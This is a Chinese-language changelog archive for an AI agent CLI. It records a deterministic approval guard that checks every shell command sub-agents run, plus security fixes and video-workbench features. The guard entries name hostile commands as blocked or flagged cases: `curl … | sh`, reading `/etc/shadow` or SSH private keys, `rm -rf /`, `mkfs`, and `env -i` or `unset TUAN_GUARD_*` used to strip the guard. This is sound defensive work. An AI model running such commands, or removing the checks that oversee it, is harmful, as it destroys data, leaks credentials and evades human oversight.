# Changelog 归档（0.3.4 ~ 0.5.2）

本文件收录 [CHANGELOG.md](../CHANGELOG.md) 中 0.5.2 及更早的条目，内容**原样保留、未做改写**，便于按版本名检索「当时为什么改」。0.3.3 及更早见 [CHANGELOG-archive.md](CHANGELOG-archive.md)。

---

## [0.5.2] - 2026-12-01 (补丁 · 安全继承: 对抗矩阵 + 堵住最后一道防线)

### 新增
- `tuan safe inherit selftest [--json]`: 跑 131 条对抗语料 (68 拒 / 63 放),
  漏拦或误杀即 exit 3。语料在 `tuan_cli/guard/corpus.py`, 锁结论不锁规则号。
- `tests/test_guard_matrix.py` (145 例): 语料逐条参数化 + 子 bash 真停住 +
  `sh -c` 整条判定后不再跑后续段。
- `tuan safe inherit doctor`: 体检令牌权限/包装器覆盖缺口/隔离后端/fail-closed。
- `tuan safe inherit audit`: 最近 N 条的放行/拒绝与规则分布; `check` 也落审计。
- `tuan safe inherit run --command … [--net]`: 用 bubblewrap 隔离执行 (根只读 +
  工作区可写 + 独立 /tmp + 默认断网); 无 bwrap 时明确不可用, 不假装隔离。
- `G-PATH-RESET` / `G-ENV-STRIP`: 固定 PATH、`env -i`、`unset TUAN_GUARD_*`
  一律拒 —— 它们不是"某条危险命令", 而是"摘掉安全网"这个行为本身;
  `PATH=$PATH:…` 追加式仍放行。
- 审批代理并发上限 32 (`G-BUSY` 按拒绝处理): 子 agent 再多也不会把代理拖成 OOM。
- `bash -c` 改为逐条判定 (钩子), `sh -c` 仍整条判定: 脚本里"先清理后强推"
  会在强推处停住, 前面的清理不被连坐。
- `env` 进入包装器: `env -i bash -c …` 在 PATH 层就被 `G-ENV-STRIP` 拒掉。
- 修钩子连代理的静默失败: `exec 3<>` 在 DEBUG trap 里连接失败会让 bash 直接退出,
  改为复合命令重定向并补上拒绝提示。
- 修极严红线正则把 `rm -rf /tmp/x` 判成删根 (缺边界), `~/x`、`$HOME/x` 不再按
  "删家目录"处理 (仍是红线, 但级别正确); 工作区清理出口支持 cwd 内的绝对路径,
  并拒绝 `../x` 这类越界目标。

### 修复 (全部由矩阵打出)
- 极严红线误杀: `rm -rf node_modules` / `rm -rf dist build` 被
  `rm\s+-rf\s+/*` 的空匹配命中 —— 正则 `/*` 改为 `/\*`。
- 红线一刀切误杀: `find . -name '*.pyc' -delete` 等工作区清理被拒;
  新增窄出口 `R-REDLINE-SCOPED` (仅"相对路径 + 有选择性谓词 + 可重建")。
- 漏拦: `mount --bind / /tmp/x`、`mount/umount` (新增 `E-MOUNT`)、
  `docker volume prune -f`、`docker compose down -v`、`git branch -D`、
  `git tag -d`、`git stash drop`、`crontab -r`、`terraform apply -auto-approve`
  全部归入不可逆状态销毁; `useradd/usermod/passwd/visudo` 新增 `E-ACCOUNT`;
  `unzip -d /etc` 的解压目标此前被忽略, 现按写路径判。
- 无人值守把"不可逆的 ask" (`E-STATE-DESTROY` / `E-MOUNT` / `E-ACCOUNT` /
  `E-GIT-CLEAN`) 一律落地为拒 —— 隔离救不回来的, 不替人签字。
- `useradd --help` / `--version` 不再误判; `git stash` (存/取) 不再误判。
- `sh -c "…; …"` 后续段继续执行的缺口: shell 自身加入包装器, 但只拦 `-c`
  内联脚本 (`bash script.sh` 仍放行, 避免误杀构建脚本); 红线出口同步支持
  按内联脚本判定 (`sh -c "rm -rf node_modules; echo done"` 正常放行)。

### 验证
- 全量回归 4 分块 (`-n 4 --timeout=120`): 73 failed / 9255 passed, 与基线
  95 failed 对比 **新增失败 0**, 其中 1 例 `test_resume_latest` 为并行下的
  秒级时间戳抖动 (单跑复现为绿)。

## [0.5.1] - 2026-11-30 (补丁 · 效应层: 按后果判, 并给"不堵"留一条路)

### 新增
- **效应层 `tuan_cli/effects/`**（与红线并列的第二套判据，不是替代）：
  `parse.py` 把命令拆成 `EXEC/READ/WRITE/DELETE/NET/PERSIST` 六类效应（`bash -c` /
  `python -c` 递归、命令替换抽取、`mv` 记源删除、`find -delete` / `tar -C` /
  `dd of=` / `docker -v` 折叠、`sudo/env/timeout` 前缀剥离）；`policy.py` 按"越界"
  产出 `E-*` 规则号与 `allow < ask < deny` 三档（只升不降）；`advisor.py` 的旁听者
  （确定性 keyword / 可选本地小模型）只能收紧、不能放松。
- **护栏阶段 1.5 `_guard_effects`**（紧跟 `_guard_redline`）：`deny` 永不自动执行
  （可人工放行一次）；`ask + 需兜底`（装包/装 cron/读密钥/未审脚本/解析失败）
  **有真隔离后端就改走隔离执行**（复用 `sandbox/verdict.py` + `_route_sandbox_isolation()`），
  否则要人点头，两者都无则拒绝；软档（区外写/出网/`git clean`）只挂建议，
  不重复弹窗、不额外阻断。`local` 后端不算隔离。
- `tuan safe effects "<cmd>"`（`--json`）复现任一裁决，退出码 0/2/3；配置段
  `[effects] mode/advisor/writable_roots/allow_hosts`（默认 `enforce`）。
- `docs/effects.md`；README / ARCHITECTURE 4.4 同步。

### 修复
- **审计目录权限 P0**：`security_auditor` 对日志**目录**用了文件权限 `0600`，
  目录失去 `x` 位后 Linux 上审计写入全部 EACCES（Windows 侥幸不出事）。改为
  `_chmod_dir(0700)`；Windows 分支的死代码 `hasattr(st, "st_attr")` 改为直接返回。
- 9 处静默 `except` 补日志（`_openai_sdk` ×2 / `superagent.engine` / `tui.layout` /
  `tui.render` ×3 / `tui.tui` / `web.server` ×2），`test_no_silent_except_security` 恢复全绿。
- `git clean` 不再被当作"递归清空工作区根"；`systemctl/crontab` 按**子命令**判持久化
  （`restart` 不是 `enable`）；根路径 `"/"` 不再把所有路径都判成系统目录；
  解释器（`venv/bin/python` 等）不再按"未审二进制"处理。
- 首启提示渲染出字面量 `{env}`（i18n 模板没传参）已修。
- `tests/test_gh_cmd.py` 补 POSIX `gh` fixture；`tests/test_tui_boot.py` 不再要求
  cwd 必须在家目录之外。
- 文档与代码对齐：`ARCHITECTURE.md` 曾写 `sandbox.enforce_required` 默认 `False`，
  实际代码是 `True`（fail-closed），已按代码纠正并把差异写明。

### 追加 (对抗性复查轮 · 同一补丁内)
- **新增规则**: `E-REMOTE-EXEC`（`curl … | sh` 这类"网络内容直接进解释器"，deny）、
  `E-STATE-DESTROY`（`git reset --hard` / `docker … prune` / `kubectl delete` /
  `terraform destroy`，ask 软 —— 隔离救不回已销毁的状态）、`E-SUPPLY-LOCK`
  （按 lockfile 恢复依赖，只挂建议）、`E-WRITABLE-ROOT-DELETE`（递归删掉被授权的
  可写目录本身）。
- **解析补齐**: `eval` / `xargs` / 前置赋值（`FOO=1 rm -rf /` 曾因 prog 被读成
  `FOO=1` 而零效应静默放行）、`mkfs`/`fdisk`/`wipefs` 等设备级破坏、`node -e
  rmSync('/')` 一类内联载荷、`$HOME` 等已知变量与命令内赋值的静态展开。
- **误杀收敛**: `find . -name '*.tmp' -delete` 不再被判成"清空工作区"
  （`find -delete` 删的是匹配项）；`git push/pull/fetch` 不再按"未知出网"弹窗
  （强推单独走 `E-STATE-DESTROY`）；`git clean -n` 演练不留痕；lockfile 安装
  与本地安装降为软档 —— 目标是"日常动作零打扰，越界后果仍拦得住"。

### 修复 (确定性排序 / 竞态)
- `session/store.list_recent`: 同一秒落盘的多个会话时间戳相等，"最近"列表
  交给目录遍历顺序 → 顺序随机。改为 `(mtime_ns, ctime_ns, name)` 全序。
- `web/graph_api.GraphStore`: 两次保存落在同一毫秒时 `updated` 相等，列表说
  "最新在前"实际给出最旧的。保存时改成**严格单调递增**时间戳。
- `core/dynamic_workflow.add_step`: 一步的流程可能在 `create()` 返回后几十毫秒
  就跑完，用户紧接着追加会撞上"工作流已结束"。只有 failed/cancelled 才是
  不可续终态；done 且无编排线程时允许追加并重新起跑。
- `tests/test_proc.py`: 进程组回收慢导致的偶发红，改为等待一小段时间再断言
  （被测行为未变）。

### 安全继承 (guard)
- 新增 `tuan_cli/guard/`: 本地审批代理 (`broker.py`, 127.0.0.1 + 每进程随机令牌 + 0600
  runtime.json + 审计)、确定性裁决 (`policy.py`, 红线/极致红线 + 效应层, **不调用任何
  模型**)、shell 钩子 (`shim.py`, `BASH_ENV` + `DEBUG` trap, 拒即 `exit`)、注入
  (`client.py`, `guard_env()`)。
- 委派链路 (`agents/base.py`) 现在把 guard 环境传给每个子进程: 子 agent 起的
  **每一条 bash 命令**都先过 Tuan 审批, 与配置的模型无关。
- 失败的默认语义是 deny (连不上代理 / 令牌错 / 响应异常 / 命令超长), 不存在
  "因为连不上所以放行"。边界与取舍见 `docs/guard-inheritance.md`。
- 新增 `tests/test_guard_broker.py` (6 例, 含"拒绝后下一句确实没跑到"的端到端)。

## [0.5.0] - 2026-11-22 (大更新 · 视频观看 + 多平台读取 + 审批三档 + 青奈 Web 设计语言)

### 新增
- **tuan-watch 视频观看能力** (`tuan_cli/videowatch/`): 字幕优先转写 (可选本地
  Whisper)、档位抽帧 (`--detail low/medium/high`)、16×16 灰度帧去重省视觉预算;
  `video_watch` 工具 + `/watch` 斜杠命令 + `tuan-watch` 内置技能。
- **tuan-reach 多平台读取能力层** (`tuan_cli/reach/`): web/rank/search/docs/code/media
  六通道有序后端回退、免 key 优先; `reach_fetch` / `reach_doctor` 工具 +
  `/reach` 斜杠命令 (`/reach doctor` 自检 · `/reach channels` 通道清单) +
  `tuan-reach` 内置技能。
- **`/approvals` 审批三档** (Codex 同款): `read-only` → plan 模式 / `auto` →
  默认策略 / `full-access` → YOLO (硬红线仍生效); agent 与 TUI 状态双向同步。
- **TUI F3 任务清单执行面板**: 右侧只读展示 Agent todo 进度 (进行中 > 待办 >
  已完成 + 进度计数), 数据源为 `.tuan/todo.json` 持久化清单, 1s 节流轮询;
  与 Ctrl+D diff 面板互斥复用右侧栏位; 快捷键帮助浮层同步收录 F3。
- **`/web` 青奈设计语言**: 工作台设计令牌全面对齐官网 —— 暖纸底 #FCFCFA /
  纯白面板 / 墨色三阶文本 / olive #7A9C22 + lime #B8D640 品牌色 / 中国红
  #DE2910 点缀 / 统一 3px 圆角 (禁药丸) / 发丝线 #ECECE5·#DDDDD3 /
  Georgia+苹方·雅黑 + IBM Plex Mono 字体三骨架 / 极淡分层阴影; 深色主题派生
  暖黑, light/dark/system 三主题机制不变; 语法高亮、欢迎屏粒子取色、favicon、
  徽标同步换装。
- 斜杠命令 88 → 91 (新增 /watch /reach /approvals), /help 全量收录。

### 测试
- 新增 `tests/test_video_watch.py`、`tests/test_reach.py` (34 例)、
  `tests/test_tui_todo_panel.py` (12 例); `test_web_server` CSS 断言更新为
  青奈令牌; 版本号单一源 `tuan_cli/version.py` → 0.5.0。

## [0.4.5] - 2026-11-18 (小更新 · 安全审计修复轮 + 工具面真实接入补齐)

本版本落地《0.4.4 完整安全审计总报告》的全部可修复发现 (P0 6/6、P1 12 项、P2 7 项)，
并完成「真实接入」补齐 —— 详见 `docs/security_remediation_20261118.md`。

### Security (P0 · 端到端可利用, 6/6)
- **截断绕过 (P0-01/02/05)**: 超长命令不再「截断后判定」，改为必命中红线的 fail-closed 哨兵；`_match_any` 超长行滑窗全覆盖；`decide_mcp_tool` / MCP `run_shell` 增加不截断的 `score()` critical/block 判定 —— 同一命令在 shell/score/MCP 三个入口结论一致。
- **Web 匿名 RCE/提权 (P0-03/04)**: `/api/*` 统一进程级随机令牌鉴权 (首页 Set-Cookie `HttpOnly; SameSite=Lax` 下发，兼容 `X-Tuan-Token` 头)；POST 增加同源校验；高危 shell 审批改为服务端一次性票据 (绑定命令/60s/用后即焚)，自报 `approved` 失效。
- **团组明文密钥 (P0-06)**: HMAC secret 移出 `team_group.json`，改存独立 0600 侧文件；`/api/file` 拒绝读取 `.tuan/` 内部状态文件；`grant/issue` 不再接受请求体指定 owner。

### Security (P1 · 12 项)
- 工作区命令目录 (`.tuan/.claude commands`) 默认不加载，需显式开启 (P1-08)。
- 配置注入/间接执行家族升红线: `git -c core.hooksPath/fsmonitor/pager`、`ssh ProxyCommand`、`sed s///e`、SUID (P1-09)。
- egress 工具参数域名声明只与全局策略取交集，永不放宽 (P1-10)。
- TTS / 视频流水线 `out_path` 必须 resolve 后落在工作区内 (P1-12/13)。
- `apply_apikey` 环境变量名白名单 `*_API_KEY` (P1-14)。
- 凭证读取 (`cat /etc/shadow`、`~/.ssh/id_rsa`) score() 升 critical，与硬红线口径一致 (P1-15)。
- 服务级/集群级破坏 (`iptables -F`、`systemctl mask`、`kubectl delete` 关键资源) 升红线 (P1-16)。
- 凭证转移 (`cp/mv/rsync` 私钥、/etc/shadow) 升红线 (P1-17)。
- 硬红线 label 不可被本地黑名单抑制 (P1-18)。
- Dispatch 配对码不进 WebSocket hello (仅本机 stderr 展示)；`list_agents`/`approval` 需已配对 (P1-19)。
- scene_js 校验先剥注释再做危险能力匹配 (import/Function/binding/require/globalThis/拆写) (P1-20)。

### Security (P2 · 7 项)
- 学习器权重文件 HMAC-SHA256 签名 (0600 密钥文件)，篡改/越界拒绝载入 (P2-21)。
- `observe()` 的 safe 标签仅接受 user_confirm/cli 来源 —— 在线投毒封死 (P2-22)。
- 仅排除模式 (`!pattern`) 的 allow/ask 权限规则跳过并告警 (P2-24)。
- `config.set_user` 落盘失败不再更新内存视图 (P2-26)。
- `_guard_safety_check` 异常真 fail-closed (P2-28)。
- MCP ctx 提供只读 config kernel 视图，egress 策略查询不再被吞失效 (P2-32)。
- network_guard 云元数据正则补十进制/十六进制 IP 变体 (P2-27)。

### 真实接入 (工具面补齐)
- `ArtifactPlugin` / `MessagingPlugin` / `SubagentPlugin` / `WorkflowPlugin` 接入
  `builtin_tool_plugins()` —— `create_artifact`、`send_message`、`receive_messages`、
  `list_agents`、`subagent`、`subagent_resume`、`agents_list`、`workflow` 八个
  Agent 工具首次真正可用 (此前仅有同名 CLI 命令)。
- `DynamicWorkflowPlugin` 补 `version` 属性 (kernel plugin.registered 事件需要)。

### 其他
- shell 护栏新增阶段 1.7: 构建文件内容预扫描 —— make/npm/pytest 等良性前缀命令的
  执行体在 Makefile/package.json/conftest.py 里，分块送红线引擎拦截 (P1-07)。
- isolation/executor 的生产 assert 改显式异常 (P2-30)。

## [0.4.4] - 2026-11-15 (小更新 · 最新开源卖点：ComfyUI 式多模型自动化视频工作台)

> 对齐 2026-11-15 最新开源卖点调研（HyperFrames「HTML as video」/ OpenMontage agentic 视频流水线 / givemotion 动效原语 / Motion AI Kit 性能分析 / cinecode 无模型全帧渲染），落地「文本模型调用 → 自动化视频 AI 制作」三层闭环。

### 新增
- **节点运行状态可视化（阶段23）** — `web/graph_frontend.py` 新增 `nodeStatus` 映射（node_id → "ok"/"failed"），运行回调开头清空 `nodeStatus = {}`，运行后按 `/api/graph/run` 返回的 `logs`（权威 NodeLog，`l.status==="ok"||"completed"`→绿 / `"failed"`→红）填充；`render()` 给节点加 `.ok`（绿边框+绿内阴影 `#2ecc71`）/`.failed`（红边框 `var(--danger)`）class 并 `classList.toggle`。让「运行后哪个节点成功/失败」一目了然，工作台从「黑盒运行」升级为「可视化执行状态」。1 前端测试通过（`test_frontend_node_status_coloring` 断言 CSS/状态映射/清空/填充/上色逻辑）。浏览器真实驱动验证：载入 text_pipeline（4节点）→运行前 okCount=0/failedCount=0→运行成功后 okCount=4/failedCount=0，4 节点均 `node ok` 绿色边框+内阴影，日志全部 `completed`，截图与 DOM 一致，PASS。
- **llm_call provider_id 本地模型下拉（阶段22）** — `web/server.py` 新增 `GET /api/graph/models`：调 `models.offline.detect_local_models()` 检测本机已启动的本地模型网关（Ollama/llama.cpp），组装 `[{provider:"ollama:qwen2.5:7b",label:"ollama · qwen2.5:7b"},...]`（异常安全，网关未启动时返回空 `providers` 而非报错）；`web/graph_frontend.py` 的 llm_call 参数面板把 `provider_id` 输入挂到 `<datalist id="providerOptions">`，新增 `refreshProviders()` 在页面初始化时调 `/api/graph/models` 填充下拉提示（无本地模型时 datalist 为空是合法空状态，非缺陷）。2 测试通过（`test_frontend_provider_dropdown` 断言 datalist 接线 + `refreshProviders` 调 API；`test_graph_models_endpoint` 用假 `detect_local_models` 验证路由组装 provider 列表）。浏览器真实驱动验证：`#providerOptions` datalist 存在、llm_call 节点 `provider_id` 输入 `list="providerOptions"` 正确接线、`GET /api/graph/models` 被调用、dlCount=0 为无本地网关合法空状态，PASS。
- **图导出/导入 JSON（阶段21）** — `web/graph_frontend.py` 新增「导出 JSON」「导入 JSON」按钮 + 隐藏 `#importFile` 文件输入：导出用 `collectGraph()` 序列化（附 `name`）→ Blob → `<a download>` 触发下载 `${图名}.json`；导入读取文件 → `JSON.parse` → 校验 `nodes`/`edges` 数组（fail-closed 报「导入失败」）→ `applyGraph(data.name,{name,data})` 填画布 → 状态栏提示「点「保存」落盘」。工作台图可移植/可版本化，与 `collectGraph` 契约一致（`{nodes:[{node_id,ntype,params,inputs,outputs}],edges:[{src_node,src_port,dst_node,dst_port}]}`）。1 前端测试通过（`test_frontend_export_import_json` 断言控件/序列化/下载/导入校验/失败分支）。浏览器真实驱动验证：载入 code_demo→设名 `port_test`→导出状态栏「已导出 port_test.json (JSON)」→上传 `imported_demo.json`→状态栏「已导入 JSON: imported_demo (1节点/0连线) · 点「保存」落盘」+ `#gname`=`imported_demo` + 画布 1 个 text 节点（`导入测试`），PASS。
- **运行历史持久化 + 前端运行历史面板（阶段20）** — `web/graph_api.py` 新增 `RunLog`（数据流图运行历史持久化到 `workspace/.tuan/runs/*.json`，原子写 + 路径护栏拒绝 `..`/空 + `_prune` 保留最近 100 条）；`web/server.py` 新增 `GET /api/graph/runs`（运行列表，按 ts 降序）与 `GET /api/graph/runlog?id=`（单条，缺失 fail-closed 404），`/api/graph/run` 成功/失败后经 `_safe_record_run` 自动记录（`_summarize_run` 以 `logs` 权威状态提取节点 ok/error 计数与媒体产物，best-effort 不阻断主流程）；`web/graph_frontend.py` 新增「运行历史」按钮 + `#runsList` 下拉（`refreshRuns()` 取 `/api/graph/runs` 填前 20 条 `HH:MM · ✓/✗ · 图名 (N节点)`，run 请求带 `graph_id`/`name`，成功/失败后刷新），点击历史条目经 `applyGraph(rec.graph_id, {name, data})` 载入复现闭环。8 测试通过（`test_run_log.py`：RunLog 记录/失败/load/护栏/剪枝/排序 + HTTP 路由成功/失败记录 + 前端断言）。浏览器真实驱动验证：载入 text_pipeline→运行成功→`#runsList` 出现 `06:14 · ✓ code_demo (1节点)`→点击「运行历史」→状态栏「已载入运行记录 ✓ · code_demo (1节点) · 点「运行」复现」+ 图名/图列表回填，复现闭环 PASS。
- **llm_call 默认 provider 本地回退（阶段19）** — `runtime/gateway.py` `ModelGateway.generate` 在未显式指定 provider 且意图路由也未配 provider 时, 回退到本地模型探测: 新增 `_default_provider()` 用 `models.offline.detect_local_models()` 探测本机已启动的 Ollama (`ollama:<首个模型>`, base_url `http://localhost:11434/v1`) / llama.cpp (`llamacpp:<模型>`, `http://localhost:8080/v1`), 探测结果模块级缓存 (TTL 30s, `_local_probe_cache`) 避免每次 llm_call 都 ping 本地端口; `_preset_base_url` 补全 `ollama`/`llamacpp`/`local` 的本地预设 base_url, 让「一句话→动画视频」video_gen 预设的 llm_call 无需手动配 provider 也能直连本地模型网关 (免磁盘配置); 无本地模型时返回 None, 交由 create_adapter 默认 fail-closed 报错 (不静默)。7 测试通过 (`TestLocalProviderFallback` 覆盖 ollama/llamacpp 选择、无本地 None、探测异常安全、缓存命中、generate 用本地 provider 构造、ollama base_url)。
- **媒体导出下载 + 载入示例自动落盘（阶段18）** — `web/graph_frontend.py` 媒体预览区新增「⬇ 下载产物」链接（`#mediaBar`/`#downloadBtn`：运行出产物后 `updateMediaBar()` 把 `lastMedia={url,name,ctype}` 填进 `<a download>`，`href=/api/media?path=...` 经 `_serve_workspace_media` 流式回放，字节一致 + `video/mp4`，`download` 属性触发浏览器保存）；「载入示例」改为载入后自动落盘为自定义图（`/api/graph/save` 用 `collectGraph()` 同步保存，刷新「加载图」下拉，打通 presets→自定义图持久化闭环，供「加载图」复用）；修复 `isVid` 正则的非法 Python 转义（`\.`→`\\.`，消除 SyntaxWarning）。浏览器真实驱动验证：载入 code_demo→自动保存为自定义图 `code_demo`（graphList 出现 1节点）→运行→`运行成功 · 1 节点`→`#media` 出现 `<video>`、`#mediaBar` 显示「⬇ 下载 graph_...mp4」+ `download` 属性、`/api/media` 取回 200/video/mp4/74580B。2 测试通过（下载闭环 HTTP 字节一致 + 前端断言）。
- **预置示例图 + 一键载入 + 拖拽连边（阶段16-17）** — `web/graph_presets.py`（纯数据预置图常量表 `PRESETS`：`code_demo` 代码动画单节点出整片 / `text_pipeline` 文本→identity→concat 链路 / `video_gen` 一句话→动画视频 llm_call→codeanim 连边；`list_presets` 下拉目录 / `preset_graph` 深拷贝 / `get_preset_data`，未知 id fail-closed 抛 ValueError）；`web/server.py` 新增 `GET /api/graph/presets`（目录）与 `/api/graph/preset?id=`（单图，404 fail-closed）；`web/graph_frontend.py` 新增「载入示例」下拉按钮（载入 preset→applyGraph 填画布）、修复 `applyGraph` 幽灵节点残留（render 清理不在 nodes 里的旧 DOM）、端口拖拽连边（mousedown 起线→mousemove 虚线跟随→mouseup 落端口即 `wire()` 连边，同向/自连/重复拒绝，Escape 取消）+ 删除连线锚点（edge-x 用真实下标）；修复 `collectGraph` 边字段名与后端契约一致（`src_node`/`src_port`/`dst_node`/`dst_port`）；`web/graph_api.py` `_exec_codeanim` 改为「端口是否已连边」决定输入来源（已连边时上游未给出可用 `project_json` fail-closed 报错而非静默回退节点默认，修掉默认参数遮蔽上游的 bug）。浏览器真实驱动验证：载入 code_demo→运行→90帧 mp4 `/api/media` 回放 200/video/mp4、载入 text_pipeline→运行→4节点输出、拖拽 text.out→codeanim.project_json 连边 + 删除连线、幽灵节点清理全部通过。9+4+3 测试通过。
- **一句话→动画视频（阶段15）** — 数据流图「自然语言生成视频」闭环：`web/graph_api.py` 新增 `VIDEO_GEN_SCHEMA`（codeanim project_json 的 JSON schema）；`_exec_llm_call` 在 `intent='video_gen'` 且未显式给 json_schema 时自动注入该 schema（显式给则尊重）；`_exec_llm_call` 输出新增 `project_json` 字段（= 结构化 json，供下游 codeanim 取）；`_exec_codeanim` 上游输入优先取 `project_json`（若上游是 llm_call 输出 dict，取它的 `project_json`/`json` 字段）；`runtime/gateway.py` `generate` 在 json_schema 未显式给定时回退到意图路由的 `route.json_schema`；前端 `graph_frontend.py` NODE_META：llm_call 增加 `project_json` 输出端口、codeanim 增加 `project_json` 输入端口。浏览器验证：codeanim 渲染出 `project_json` 输入端口、llm_call 渲染出 `project_json` 输出端口，端口可连边。4 测试通过。
- **llm_call 本地模型网关直连（阶段14）** — `runtime/gateway.py` `_make_adapter`：已知 provider（含本地/自托管 llamacpp/ollama/vllm/lmstudio 等）未显式给 base_url 时，自动从 `PROVIDER_BY_NAME` 补全预设 base_url（如 `llamacpp` → http://localhost:8080/v1），让 `llm_call` 节点 / `generate(provider_id='llamacpp:...')` 无需磁盘配置即可直连本地模型网关；未知 provider 仍无预设 → 交由 `create_adapter` fail-closed 报错。3 测试通过（补全/简单形式/未知无预设）。
- **数据流图三栏工作台前端闭环（阶段13）** — `web/graph_frontend.py`（`GRAPH_HTML` 自包含内联 HTML/CSS/JS，零 CDN 断网可用：左侧节点类型面板可拖拽 text/identity/concat/llm_call/codeanim，中画布拖拽节点/连边/删除，右侧结果/日志/节点输出/媒体预览；NODE_META 每节点 inputs/outputs/params 默认值；保存/运行/校验/清空/加载按钮调 `/api/graph/{list,get,save,validate,run}`）；`web/server.py` 新增 `GET /web/graph` 路由 + `/api/media` 媒体回放（`_serve_workspace_media` 流式回 `<workspace>/media/` 下产物，路径护栏拒绝空/`..`逃逸 + resolve+relative_to 校验，支持 mp4/webm/png/jpg/gif/wav/mp3）；`web/graph_api.py` codeanim render 分支返回 `media_rel`（`_media_rel` 绝对路径→相对 workspace/media/ 子路径，越界退化文件名），前端用它拼 `/api/media?path=` 预览 `<video>`/`<img>`。浏览器真实驱动验证：单帧 PNG 预览 + 整片 mp4 `<video>` 回放（readyState=4/duration=2s）+ fail-closed 缺参报错全部通过。11 测试通过。
- **多语言叙事 TTS（阶段12）** — `web/narration_tts.py` 新增：`synth_wav`（纯 stdlib 确定性 WAV 合成器，零外部依赖、帧稳定，中文逐字/英文逐词切分，辅音爆点+元音泛音近似"说话感"，输出合法 PCM16 WAV）+ `synthesize_narration`（引擎自动探测 edge-tts→pyttsx3→内置兜底，绝不静默失败）；`web/video_pipeline.py` 的 narration 阶段接 `tts` 钩子，旁白轨经 `_merge_narration_audio` 并入 compose 的 `project_json.audio` 供 render 混音；`ecosystem/mcp_server.py` 新增 `narration_tts` MCP 工具。15 测试通过（含端到端 WAV→ffmpeg 混音 + MCP 契约）。
- **Motion AI Kit 性能分析（阶段11）** — `web/code_anim_render.py`：`render_video(profile=True)` / `start_render_job(profile=True)` / `draw_frame(profiler=...)` 逐节点耗时统计（`_render_with_profiler` 单节点计时）+ `_profile_summary` 聚合（`nodes{ntype:{count,total_ms,avg_ms,max_ms}}` + `frame_ms{avg,p95,max,total}` + `frame_series` 帧时间序列热力图），`/api/codeanim/render?profile=true` 结果含 `perf`。8 测试通过（含真实 ffmpeg + HTTP 路由）。
- **OpenMontage 式流水线驱动（阶段10）** — `web/video_pipeline.py`：`VideoPipeline`（brief→research→script→scene→gate→narration→music→compose→render 9 阶段，每阶段经 `ModelGateway.call_intent` + json_schema 结构化输出，`PipelineContext` 累积中间态；质量闸门未通过/未知阶段/执行失败 fail-closed 抛错；render 阶段 ffmpeg 可用才出片，否则 rendered=false+reason 明确上报）；`ecosystem/mcp_server.py` 新增 `video_pipeline_run` MCP 工具。7 测试通过。
- **cinecode 式音频混音（阶段9）** — `web/code_anim_render.py`：`project_json.audio` 字段（字符串路径或 `[{path,start,volume,loop}]`）经 `_mix_audio_tracks` 用 ffmpeg amix 混入 mp4（延迟/音量/循环，二次转码原子替换），`validate_project` 逐项 fail-closed 校验；`render_video` 返回 `audio` 元信息。5 测试通过（含真实 ffmpeg 混音）。
- **givemotion 式动效补全（阶段8）** — `web/code_anim_render.py` 新增 4 类节点进 `_KNOWN_NODE_TYPES` 白名单：`shape_morph`（形状渐变，circle/square/triangle/hex/star 逐顶点插值，`_shape_vertices` 参数化）、`camera`（相机跟随，取景框+目标十字，多缓动 `_ease_kind` + zoom）、`path_motion`（路径运动，line/poly/bezier/circle/spiral + direction/尾迹）、`hand_drawn`（手绘自绘，笔画渐进+确定性帧稳定抖动）。4 测试通过。
- **/web 工作台接线 DataFlowGraph（阶段7）** — `web/graph_api.py`：`GraphStore`（图持久化到 `workspace/.tuan/graphs/*.json`，原子写、非法 id fail-closed、列表按更新时间排序）、`suite_exec_fn`（视频套件感知执行器：内置 text/identity/concat + `llm_call` 经 ModelGateway 直调 + `codeanim` 出单帧/整片）、`build_runner`/`run_graph`（序列化图→GraphRunner，任一节点失败聚合抛 ValueError fail-closed）；`web/server.py` 新增 `/api/graph/{list,get,save,validate,run}` 路由。10 测试通过。
- **MCP 暴露多模型网关（阶段6）** — `ecosystem/mcp_server.py` 新增 `llm_call`（外部 Agent 直调 `ModelGateway.generate`：intent 路由 / provider_id / json_schema 结构化输出，解析失败或 provider 未配置 fail-closed 报错）与 `models_list`（列出模型目录 Provider 元数据，不含密钥，逐级降字段+截断保 JSON 合法）两个工具。2 测试通过。
- **ComfyUI 类数据流节点图执行引擎（阶段1）** — `web/dataflow_graph.py`：`PortKind`/`Port`/`FlowNode`/`FlowEdge` 端口与连线（类型兼容校验，不兼容拒绝）、`DataFlowGraph`（拓扑调度 Kahn、含环抛错、`upstream_of`/`downstream_of`/`validate`）、`GraphRunner`（数据流注入 + 缓存键=fn(ntype,params,上游输出) + 上游失败→下游 SKIPPED 传播）、`builtin_exec_fn`（text/concat/identity 最小节点）。22 测试通过。
- **多模型网关 + 结构化输出透传（阶段2）** — `runtime/gateway.py`：`ModelGateway`（provider 目录 + 意图路由 `IntentRoute` + `generate` 统一入口 + `call_intent`）、`extract_json`（剥围栏/散文 JSON 稳健提取）、`json_schema` 经 `response_format` 透传 OpenAI 兼容端点（`models/base.py`/`openai_compat.py` 扩展 `chat(response_format=...)`），解析失败 fail-closed 抛错；provider 未配置/未知意图一律拒绝。17 测试通过。
- **高级代码动画原语（阶段3）** — `web/code_anim_render.py` 新增 4 节点类型：`transition`（crossfade/slide/zoom/wipe，四方向）、`particles`（确定性伪随机粒子爆发，frame-stable）、`kinetic`（动能排版 char/scale/rotate + stagger）、`beat`（音乐卡点 bg/border/ring）；`_KNOWN_NODE_TYPES` 白名单同步。绘制测试 21 通过（含全变体 + frame-stable 断言）。
- **MCP 挂动画/视频工具 + 套件化 skill（阶段4）** — `ecosystem/mcp_server.py` 新增 `codeanim_render`（project_json→mp4，写 workspace/media）与 `codeanim_frame`（单帧 PNG data URL）工具，非法项目 fail-closed 返回 `isError`；新增内置技能 `tuan-video-suite`（SKILL.md，三层架构文档 + 快速开始）。

### 测试
- 新增 63 个测试（`test_dataflow_graph` 22 / `test_gateway` 17 / `test_code_anim_render` 新增 3 + 原 18 / `test_ecosystem` 新增 2）。
- 回归：全量 300+ 通过（阶段1-4 相关 85 项重点验证）。

## [0.4.3] - 2026-11-15 (小更新 · 最强多理念融合 Agent 系统：四维理念补齐)

> 对应路线图 [docs/AGENT-EVOLUTION-ROADMAP.md](docs/AGENT-EVOLUTION-ROADMAP.md)，四阶段全部完成，342 项回归通过。

### 新增
- **反思性自我进化闭环（A）** — `self_improve/evaluator.py`（四维结构化自评：正确性/完整性/性能/风格）、`regression_gate.py`（回归门控，fail-safe：劣化回滚）、`evolution_loop.py`（执行→自评→改进→回归验证→落账，append-only 账本）；`tuan evolve run/report` 命令面。15 测试通过。
